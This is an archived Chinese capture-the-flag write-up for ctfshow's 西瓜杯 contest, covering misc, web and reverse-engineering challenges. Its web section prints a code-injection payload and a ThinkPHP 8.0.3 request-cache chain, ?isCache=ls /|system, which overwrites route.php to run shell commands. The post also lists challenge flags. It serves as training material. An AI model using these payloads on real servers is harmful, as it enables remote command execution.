---
title: 西瓜杯wp及复现 n0o0b
author: n0o0b
blog_name: n0o0b's blog - 程序可以逆向，人生可以吗
blog_url: https://www.n0o0b.com/
source_url: https://www.n0o0b.com/archives/dd79eb68-3dbb-4463-8f69-cd1876fda081
published_at: '2027-01-02'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags: []
summary: misc 二维码拼图 ctfshow{2408979e-b2be-4442-b4d9-679ccb5b8298} web CodeInject
license: 版权归原作者所有
content_hash: sha256:697ccf17ed4cb2f4afa7963c66f9a47068dc1ca1258a49d43dea5705a32627f5
---

> **原文标题**：西瓜杯wp及复现 n0o0b
> **作者 / 博客**：n0o0b（[n0o0b's blog - 程序可以逆向，人生可以吗](https://www.n0o0b.com/)）
> **原文链接**：<https://www.n0o0b.com/archives/dd79eb68-3dbb-4463-8f69-cd1876fda081>
> **发布日期**：2027-01-02 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# misc

## 二维码拼图

![屏幕截图 2024-07-05 232719](https://oss.n0o0b.com/img/202407052328190.png)

![屏幕截图 2024-07-05 232645](https://oss.n0o0b.com/img/202407052328184.png)

ctfshow{2408979e-b2be-4442-b4d9-679ccb5b8298}

# web

## CodeInject

![image-20240705202008290](https://oss.n0o0b.com/img/202407052020428.png)

```
1=system("cat /000f1ag.txt")
```

ctfshow{375b20aa-248f-421d-b570-cfdbf5fab5d6}

## tpdoor

给了部分源码

```php
<?php

namespace app\controller;

use app\BaseController;
use think\facade\Db;

class Index extends BaseController
{
    protected $middleware = ['think\middleware\AllowCrossDomain','think\middleware\CheckRequestCache','think\middleware\LoadLangPack','think\middleware\SessionInit'];
    public function index($isCache = false , $cacheTime = 3600)
    {

        if($isCache == true){		//弱类型
            $config = require  __DIR__.'/../../config/route.php';
            $config['request_cache_key'] = $isCache;
            $config['request_cache_expire'] = intval($cacheTime);
            $config['request_cache_except'] = [];
            file_put_contents(__DIR__.'/../../config/route.php', '<?php return '. var_export($config, true). ';');
            return 'cache is enabled';
        }else{
            return 'Welcome ,cache is disabled';
        }
    }

}
```

报错发现版本为V8.0.3

![image-20240712141307010](https://oss.n0o0b.com/img/202407121413908.png)

21行关键位置，文件写入，估计是利用route.php

![image-20240711230601783](https://oss.n0o0b.com/img/202407112306904.png)

![image-20240711230458148](https://oss.n0o0b.com/img/202407112305057.png)

查看thinkphp源码

/config/route.php

![image-20240712143842180](https://oss.n0o0b.com/img/202407121438434.png)

通过

`$config = require __DIR__.'/../../config/route.php';`

`$config['request_cache_key'] = $isCache;`

GET传参`isCache`改变`$config`中`request_cache_key`对应值，然后通过 `file_put_contents(__DIR__.'/../../config/route.php', '<?php return '. var_export($config, true). ';');`

覆写进route.php

![image-20240712145628341](https://oss.n0o0b.com/img/202407121456501.png)

在中间件WWW\tp\vendor\topthink\framework\src\think\middleware\CheckRequestCache.php中，每次请求都会读取`route.php`中`request_cache_key`对应值，赋给$key

![image-20240712152615972](https://oss.n0o0b.com/img/202407121526057.png)

再传入parseCacheKey函数

![image-20240712151659054](https://oss.n0o0b.com/img/202407121517529.png)

而parseCacheKey中

```php
        if (true === $key) {
            // 自动缓存功能
            $key = '__URL__';
        } elseif (str_contains($key, '|')) {
            [$key, $fun] = explode('|', $key);
        }
```

及

```php
        if (isset($fun)) {
            $key = $fun($key);
        }
```

`$key`通过 `explode`函数分割‘|’前`$key`后`$fun`，构造`[参数]|[可变函数]`执行RCE

因此，我们先get传一次`?isCache=ls /|system`覆写进route.php

![屏幕截图 2024-07-12 135543](https://oss.n0o0b.com/img/202407121555041.png)

再任意请求一次传入中间件CheckRequestCache.php中parseCacheKey函数执行

![屏幕截图 2024-07-12 135535](https://oss.n0o0b.com/img/202407121555027.png)

发现只能执行一次，后续无论怎么请求都是执行`ls /`，其实是全局请求缓存有效时间被固定3600s写入config了

![image-20240712155959705](https://oss.n0o0b.com/img/202407121600067.png)

每次传的时候设置一下cacheTime就行，如

> ?isCache=ls%20/|system&cacheTime=3

![image-20240712161536755](https://oss.n0o0b.com/img/202407121615694.png)

ctfshow{0a2bb4b0-ec7c-404f-abc5-ffa9b4bbef8b}

# RE

## pe

> 修复pe头可以获flag

![image-20240705204414745](https://oss.n0o0b.com/img/202407052044767.png)

![image-20240705204418999](https://oss.n0o0b.com/img/202407052044021.png)

![image-20240705204437872](https://oss.n0o0b.com/img/202407052044896.png)

CTFShow{i95f5417b37c5e8019372de8737fI}

## 一个西瓜切两半你一半我一半

pyc逆向

正宗太极: 一个西瓜切两半你一半我一半
乃乾觅甯剏乳厡侻丨厏扝乌博丿乜规甲剌乶厝侥丿卻扚丠厘丿乎覟瓬剤

```python
#!/usr/bin/env python
# visit https://tool.lu/pyc/ for more information
# Version: Python 3.6

flag = 'ctfshow{this_is_fake_flag}'
key = '这是假的密钥'
tmp = ''
for i in flag:
    tmp += chr(ord(i) - 32)

crypt = ''
for i in range(len(tmp)):
    crypt += chr(ord(tmp[i]) + ord(key[i % len(key)]))

print(crypt)
```

解密

```python
crypt = '乃乾觅甯剏乳厡侻丨厏扝乌博丿乜规甲剌乶厝侥丿卻扚丠厘丿乎覟瓬剤'
key = '一个西瓜切两半你一半我一半'

# Step 1: Decrypt using key
tmp = ''
for i in range(len(crypt)):
    tmp += chr(ord(crypt[i]) - ord(key[i % len(key)]))

# Step 2: Reverse ASCII offset
flag = ''
for i in range(len(tmp)):
    flag += chr(ord(tmp[i]) + 32)

print(flag)  # Output: ctfshow{this_is_fake_flag}
```

ctfshow{Hell0_Reverse_Qi@n_D@0}

## easy_re

## 探索进制的奥秘

![](https://oss.n0o0b.com/img/202407060006040.png)

![屏幕截图 2024-07-06 000648](https://oss.n0o0b.com/img/202407060006826.png)

CTFShow{Thank_CTFSHOW_Sky}

## E

逆个🥚

![屏幕截图 2024-07-06 004533](https://oss.n0o0b.com/img/202407060047669.png)

本来盲猜换表，没想到直接base64

![屏幕截图 2024-07-06 004903](https://oss.n0o0b.com/img/202407060049814.png)

CTFSHOW{JIAMI_SHOW_YAN}

# 总结

web手web是做不了一点，RE倒是差点AK，果然，我不配当web手，重生之我是re手
